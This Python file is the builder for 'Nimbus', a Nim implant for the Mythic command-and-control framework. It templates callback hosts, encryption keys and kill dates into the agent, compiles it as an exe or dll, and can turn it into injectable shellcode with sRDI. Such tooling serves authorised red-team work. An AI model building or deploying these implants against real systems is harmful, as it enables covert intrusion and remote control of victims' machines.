from mythic_container.PayloadBuilder import *
from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *
import sys
import json
import asyncio
import os
import pathlib
from shutil import copytree
import tempfile
import zipfile
sys.path.insert(1, '/opt')
import ShellcodeRDI

#define your payload type class here, it must extend the PayloadType class though
class Nimbus(PayloadType):

    name = "nimbus"  # name that would show up in the UI
    file_extension = "zip"  # default file extension to use when creating payloads
    author = "@0xtb"  # author of the payload type
    mythic_encrypts = True
    supported_os = [  # supported OS and architecture combos
        SupportedOS.Windows, SupportedOS.Linux # update this list with all the OSes your agent supports
    ]
    wrapper = False  # does this payload type act as a wrapper for another payloads inside of it?
    # if the payload supports any wrapper payloads, list those here
    wrapped_payloads = [] # ex: "service_wrapper"
    note = "A little agent written in Nim to infiltrate everything"
    supports_dynamic_loading = True  # setting this to True allows users to only select a subset of commands when generating a payload
    build_parameters = [
        #  these are all the build parameters that will be presented to the user when creating your payload
        BuildParameter(
            name="os",
            parameter_type=BuildParameterType.ChooseOne,
            description="Choose target OS",
            choices=["windows", "linux"],
            default_value="windows",
            ),
        BuildParameter(
            name="lang",
            parameter_type=BuildParameterType.ChooseOne,
            description="Choose the language the implant will be compiled in",
            choices=["C", "C++"],
            ),
        BuildParameter(
            name="build",
            parameter_type=BuildParameterType.ChooseOne,
            description="Choose if implant is built in debug mode or release mode. If in debug mode, source will be embedded in the comments and more output is shown",
            default_value="release",
            choices=["release", "debug"],
            ),
        BuildParameter(
            name="arch",
            parameter_type=BuildParameterType.ChooseOne,
            description="Target architecture",
            choices=["x64", "x86"],
            default_value="x64",
            ),
        BuildParameter(
            name="format",
            parameter_type=BuildParameterType.ChooseOne,
            description="Choose format for output",
            choices=["exe", "dll", "bin"],
            ),
        BuildParameter(
            name="chunk_size",
            parameter_type=BuildParameterType.String,
            default_value="512000",
            description="Provide a chunk size for large files",
            required=False,
            ),
        BuildParameter(
            name="default_proxy",
            parameter_type=BuildParameterType.Boolean,
            default_value=False,
            required=False,
            description="Use the default proxy on the system",
            ),
    ]
    #  the names of the c2 profiles that your agent supports
    c2_profiles = ["http"]
    # Container layout: this file lives at /Mythic/mythic/agent_functions/builder.py,
    # so the payload root is two levels up. Set these explicitly because
    # mythic-container's defaults (./nimbus/...) don't match this layout.
    agent_path = pathlib.Path(__file__).resolve().parents[2]
    agent_code_path = agent_path / "agent_code"
    agent_browserscript_path = agent_path / "mythic" / "browser_scripts"
    # NOTE: mythic-container (the modern library) has no payload-level
    # `support_browser_scripts`; per-command browser scripts (download.js,
    # execute_assembly.js) are declared on the CommandBase classes and picked
    # up automatically from the browser_scripts/ folder.
    #translation_container = None
    # after your class has been instantiated by the mythic_service in this docker container and all required build parameters have values
    # then this function is called to actually build the payload
    async def build(self) -> BuildResponse:
        # this function gets called to create an instance of your payload
        resp = BuildResponse(status=BuildStatus.Error)
        output = ""
        special_files_map = {
                "config.nim": {
                    "CallBackHosts": "",
                    "PayloadUUID": self.uuid,
                    "UserAgent": "",
                    "HostHeader": "",
                    "Param": "",
                    "ChunkSize": "",
                    "DefaultProxy": "",
                    "ProxyAddress": "",
                    "ProxyUser": "",
                    "ProxyPassword": "",
                    "Sleep": "",
                    "Jitter": "",
                    "KillDate": "",
                    "GetUrl": "",
                    "PostUrl": "",
                    "Psk": "",
                },
        }

        try:
            # make a temp directory for it to live
            agent_build_path = tempfile.TemporaryDirectory(suffix=self.uuid)
            # shutil to copy payload files over
            copytree(self.agent_code_path, agent_build_path.name, dirs_exist_ok=True)
            # first replace everything in the c2 profiles
            file1 = open("{}/utils/config.nim".format(agent_build_path.name), 'r').read()
            file1 = file1.replace('payload_uuid', self.uuid)
            #file1 = file1.replace('%CHUNK_SIZE%', self.get_parameter('chunk_size'))
            #file1 = file1.replace('%DEFAULT_PROXY%', "{}".format(self.get_parameter('default_proxy')))
            profile = None
            is_https = False
            aespsk_val = ""
            c2 = self.c2info[0]
            profile = c2.get_c2profile()['name']
            if profile not in self.c2_profiles:
                resp.build_message = "Invalid c2 profile name specified"
                return resp
            params = c2.get_parameters_dict()
            cb_host = str(params.get("callback_host", ""))
            if cb_host.lower().startswith("https://"):
                # The agent's http client is built without SSL support (a
                # clean Windows target has no OpenSSL DLLs), so an https://
                # callback host can never connect. Fail loudly at build time
                # instead of shipping a payload that errors with
                # "SSL support is not available" on the target.
                resp.build_message = (
                    f"Invalid callback_host '{cb_host}': the nimbus agent does not "
                    "support TLS. Use http:// (the http C2 profile's port 80 is plain "
                    "HTTP) for the callback host."
                )
                return resp
            for key, val in params.items():
                if key == "AESPSK":
                    # crypto choose-one: dict with enc_key/dec_key, or None when "none"
                    if isinstance(val, dict) and val.get("enc_key"):
                        aespsk_val = val["enc_key"]
                elif key == "headers" and isinstance(val, dict):
                    # Mythic 3.x moved User-Agent / Host into a headers dict;
                    # map them onto the config.nim placeholders
                    file1 = file1.replace("USER_AGENT", str(val.get("User-Agent", "")))
                    file1 = file1.replace("domain_front", str(val.get("Host", "")))
                elif not isinstance(val, str):
                    file1 = file1.replace(key, json.dumps(val))
                else:
                    file1 = file1.replace(key, val)
            with open("{}/utils/config.nim".format(agent_build_path.name), 'w') as f:
                f.write(file1)

            out_ext = '.dll' if self.get_parameter('format') == 'bin' else '.dll' \
                      if self.get_parameter('format') == 'dll' else '.exe'

            # TODO research --passL:-W --passL:ldl
            resp.build_message += f'format: {self.get_parameter("format")}\n'
            resp.build_message += f'aespsk_val: {aespsk_val}\n'
            # Windows builds static-link the mingw runtimes (--passL:-static) so the
            # resulting exe has no libgcc_s_seh-1.dll / libwinpthread-1.dll /
            # libstdc++-6.dll dependencies on a clean target machine.
            command = f"nim --threads:on --mm:arc --tlsEmulation:on {'c' if self.get_parameter('lang') == 'C' else 'cpp'} {'--os:linux --passL:-W --passL:-ldl' if self.get_parameter('os') == 'linux' else '--passL:-static'} -f -d:mingw {'-d:debug --hints:on --nimcache:' + agent_build_path.name if self.get_parameter('build') == 'debug' else '-d:release --hints:off'} {'-d:AESPSK=' + aespsk_val if len(aespsk_val) > 2 else ''} --opt:size --passC:-flto --passL:-flto --passL:-s {'--app:lib' if self.get_parameter('format') == 'dll' or self.get_parameter('format') == 'bin' else ''} {'--nomain' if self.get_parameter('format') == 'dll' or self.get_parameter('format') == 'bin' else ''} {'--embedsrc:on' if self.get_parameter('build') == 'debug' else ''} --cpu:{'amd64' if self.get_parameter('arch') == 'x64' else 'i386'} --out:{self.name}{out_ext} c2/base.nim"
            resp.build_message += f'command: {command}\n attempting to compile...\n'
            proc = await asyncio.create_subprocess_shell(command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE, cwd=agent_build_path.name)
            stdout, stderr = await proc.communicate()
            if stdout:
                resp.build_message += f'[stdout]\n{stdout.decode()}\n'
            if stderr:
                resp.build_message += f'[stderr]\n{stderr.decode()}\n'
            resp.build_message += f'appending output: {output}\n'
            resp.build_message += 'Attempting to zip output\n'

            if self.get_parameter('format') != "bin":
                zipfile.ZipFile(f'{agent_build_path.name}/{self.name}.zip', 'w').write(f'{agent_build_path.name}/{self.name}{out_ext}')
            else:
                resp.build_message += f'Its shellcode so we sRDI it: {agent_build_path.name}/{self.name}\n'
                shellcode_path = "{}/loader.bin".format(agent_build_path.name)
                resp.build_message += f'This is our shellcode path: {shellcode_path}\n'
                #converterPath = "/Mythic/agent_code/ConvertToShellcode.py"
                #command = "chmod 777 {}; chmod +x {}".format(converterPath, converterPath)
                #proc = await asyncio.create_subprocess_shell(command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
                #stdout, stderr = await proc.communicate()
                #if stdout:
                #    output += f'[stdout]\n{stdout.decode()}\n'
                #if stderr:
                #    output += f'[stderr]\n{stderr.decode()}\n'

                #command = f'python3 {converterPath} -f Run -c -i -d 7 {agent_build_path.name}/{self.name}'
                #proc = await asyncio.create_subprocess_shell(command, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE, cwd=agent_build_path.name)
                #stdout, stderr = await proc.communicate()
                #if stdout:
                #    output += f'[stdout]\n{stdout.decode()}\n'
                #if stderr:
                #    output += f'[stderr]\n{stderr.decode()}\n'
                #resp.build_message += f'appending output: {output}\n'

                dll = open(f'{agent_build_path.name}/{self.name}{out_ext}', 'rb').read()
                shellcode = ShellcodeRDI.ConvertToShellcode(dll, ShellcodeRDI.HashFunctionName('Run'), flags=0x5)
                with open(shellcode_path, 'wb') as f:
                    f.write(shellcode)
                if (not os.path.exists(shellcode_path)):
                    resp.build_message += "Failed to create shellcode"
                    resp.status = BuildStatus.Error
                    resp.payload = b""
                else:
                    zipfile.ZipFile(f'{agent_build_path.name}/{self.name}.zip', 'w').write(f'{shellcode_path}')

            resp.payload = open(f'{agent_build_path.name}/{self.name}.zip', 'rb').read()
            resp.build_message += 'Successfully built and zipped\n'
            resp.status = BuildStatus.Success
        except Exception as e:
            import traceback, sys
            exc_type, exc_value, exc_traceback = sys.exc_info()
            resp.build_message += f"Error building payload: {e} traceback: " + repr(traceback.format_exception(exc_type, exc_value, exc_traceback))
        return resp
